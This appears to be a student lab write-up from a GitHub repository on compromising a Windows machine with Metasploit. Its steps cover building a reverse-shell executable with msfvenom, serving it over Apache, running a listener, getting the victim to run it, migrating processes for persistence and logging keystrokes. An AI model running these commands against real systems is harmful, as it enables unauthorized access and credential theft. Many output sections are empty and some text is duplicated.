<img width="690" height="107" alt="Screenshot 2026-12-04 231853" src="https://github.com/user-attachments/assets/9441e4dd-7c2f-4514-ae53-42b26899c30c" /># Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
<img width="815" height="345" alt="Screenshot 2026-12-04 231749" src="https://github.com/user-attachments/assets/c3926446-2cc6-4b20-804d-2e98b0bbaaf9" />



Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
<img width="802" height="116" alt="Screenshot 2026-12-04 231810" src="https://github.com/user-attachments/assets/d8b15069-c14b-47d1-8f1f-2ca624a6c8e2" />


copy the fun.exe into the apache /var/www/html folder
## OUTPUT:

<img width="802" height="116" alt="Screenshot 2026-12-04 231810" src="https://github.com/user-attachments/assets/d8b15069-c14b-47d1-8f1f-2ca624a6c8e2" />


Start apache server
sudo systemctl apache2 start
## OUTPUT:


Check the status of apache2
## OUTPUT:



Invoke msfconsole:
## OUTPUT:




Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:



Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:




On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:



On kali/parrot give the command exploit
## OUTPUT:



To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:



The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:


at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:



Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:




keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
